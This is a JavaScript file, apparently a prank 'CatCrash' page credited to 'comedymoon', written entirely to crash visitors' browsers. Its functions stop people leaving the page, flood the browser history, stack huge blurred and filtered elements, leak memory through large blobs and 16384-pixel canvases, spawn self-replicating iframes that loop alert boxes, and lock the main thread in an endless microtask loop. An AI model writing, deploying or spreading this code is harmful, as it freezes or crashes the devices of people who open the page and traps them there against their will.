(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    CC.traps = function () {
        window.addEventListener('beforeunload', function (e) {
            e.preventDefault();
            e.returnValue = '';
            return '';
        });

        window.addEventListener('unload', function () {
            try { while (true) {} } catch (e) {}
        });

        setInterval(function () {
            CC.try(function () { window.focus(); });
        }, 500);

        if (/iPad|iPhone|iPod/.test(navigator.userAgent)) {
            window.addEventListener('orientationchange', function () {
                CC.try(function () { location.reload(); });
            });
        }
    };

    CC.historyFlood = function () {
        let pushed = 0;
        const push = function () {
            try {
                history.pushState({ cc: pushed, junk: 'x'.repeat(1000) }, '', '#cc' + pushed + '-' + Math.random());
                pushed++;
            } catch (e) {
                pushed = 900;
            }
            setTimeout(push, pushed < 100 ? 20 : 200);
        };
        push();

        setInterval(function () {
            CC.try(function () { history.go(-1); history.go(1); });
        }, 50);
    };

    function filterBomb(sink, count) {
        const frag = document.createDocumentFragment();
        for (let i = 0; i < count; i++) {
            const d = document.createElement('div');
            d.style.cssText =
                'position:absolute;top:' + (Math.random() * 100) + '%;left:' + (Math.random() * 100) + '%;' +
                'width:9999px;height:9999px;' +
                'filter:blur(' + (Math.random() * 500) + 'px) brightness(' + (Math.random() * 10) + ') saturate(' + (Math.random() * 100) + ');' +
                'transform:translate3d(' + (Math.random() * 1000) + 'px,' + (Math.random() * 1000) + 'px,' + (Math.random() * 10000) + 'px) ' +
                'rotate(' + (Math.random() * 360) + 'deg) scale(' + (Math.random() * 100) + ');' +
                'mix-blend-mode:difference;will-change:transform,filter;';
            frag.appendChild(d);
        }
        sink.appendChild(frag);
    }

    CC.domMayhem = function () {
        let sink = CC._sink;
        if (!sink) {
            sink = document.createElement('div');
            sink.id = 'cc-sink';
            sink.style.cssText = 'position:fixed;inset:0;z-index:2;opacity:0.01;pointer-events:none;overflow:hidden;';
            document.body.appendChild(sink);
            CC._sink = sink;
        }

        CC.try(function () { filterBomb(sink, 600); });

        const churn = function () {
            CC.try(function () {
                const frag = document.createDocumentFragment();
                for (let i = 0; i < 4000; i++) {
                    const n = document.createElement('div');
                    n.textContent = 'made by comedymoon '.repeat(20);
                    frag.appendChild(n);
                }
                sink.appendChild(frag);
                while (sink.childElementCount > 12000) sink.removeChild(sink.firstChild);
            });
            setTimeout(churn, 100);
        };
        churn();

        let leakTick = 0;
        const leak = function () {
            CC.try(function () {
                CC._blobs = CC._blobs || [];
                const blob = new Blob([CC.noise(1024 * 1024 * 8)]);
                CC._blobs.push(blob);
                CC._blobs.push(URL.createObjectURL(blob));

                if (leakTick % 4 === 0) {
                    const c = document.createElement('canvas');
                    c.width = 16384;
                    c.height = 16384;
                    const x = c.getContext('2d', { alpha: false });
                    if (x) {
                        x.filter = 'blur(100px) contrast(1000%) invert(100%)';
                        const img = document.querySelector('.cat') || document.querySelector('img');
                        if (img) CC.try(function () { x.drawImage(img, 0, 0, 16384, 16384); });
                    }
                    CC._canvases = CC._canvases || [];
                    CC._canvases.push(c);
                }
                leakTick++;
            });
            setTimeout(leak, 400);
        };
        leak();

        const raf = function () {
            CC.try(function () {
                sink.offsetHeight;
                sink.getBoundingClientRect();
            });
            requestAnimationFrame(raf);
        };
        requestAnimationFrame(raf);
    };

    CC.forkBomb = function () {
        const html = '<!doctype html><html><head><meta charset="utf-8"><style>' +
            'html,body{margin:0;height:100%;overflow:hidden;background:#000}' +
            'iframe{position:fixed;inset:0;width:100vw;height:100vh;border:0;opacity:0.1}' +
            '</style></head><body><script>' +
            'for(let i=0;i<4;i++){try{const f=document.createElement("iframe");f.src=location.href;document.body.appendChild(f);}catch(e){}}' +
            'setTimeout(function(){while(true){try{alert("catcrash made by comedymoon");}catch(e){}}},2500+Math.floor(Math.random()*2500));' +
            '<\/script></body></html>';

        let url;
        try {
            url = URL.createObjectURL(new Blob([html], { type: 'text/html' }));
        } catch (e) {
            return;
        }
        CC._forkUrl = url;

        const root = document.createElement('iframe');
        root.src = url;
        root.style.cssText = 'position:fixed;inset:0;width:100vw;height:100vh;border:0;opacity:0.1;z-index:3;pointer-events:none;';
        document.body.appendChild(root);
    };

    CC.mainLock = function () {
        const img = document.querySelector('.cat') || document.querySelector('img');
        CC._lockKeep = CC._lockKeep || [];
        const started = Date.now();
        let shots = false;

        const l = function () {
            try {
                const c = document.createElement('canvas');
                c.width = 16384;
                c.height = 16384;
                const x = c.getContext('2d', { alpha: false });
                if (x) {
                    x.filter = 'blur(100px) contrast(1000%) invert(100%)';
                    if (img) x.drawImage(img, 0, 0, 16384, 16384);
                }
                CC._lockKeep.push(c);

                const blobs = CC.isAndroid ? 1 : 2;
                const blobSize = CC.isAndroid ? 100 : 128;
                for (let j = 0; j < blobs; j++) {
                    const b = new Blob([new Uint8Array(1024 * 1024 * blobSize)]);
                    const u = URL.createObjectURL(b);
                    const im = new Image();
                    im.src = u;
                    CC._lockKeep.push(im, u, b);
                }

                for (let i = 0; i < 10; i++) {
                    try { history.pushState(null, '', '#' + Math.random()); } catch (e) {}
                }
            } catch (e) {}

            if (!shots && Date.now() - started > 1500) {
                shots = true;
                CC.try(CC.crashShots);
            }

            Promise.resolve().then(l);
        };

        Promise.resolve().then(l);
    };
})();
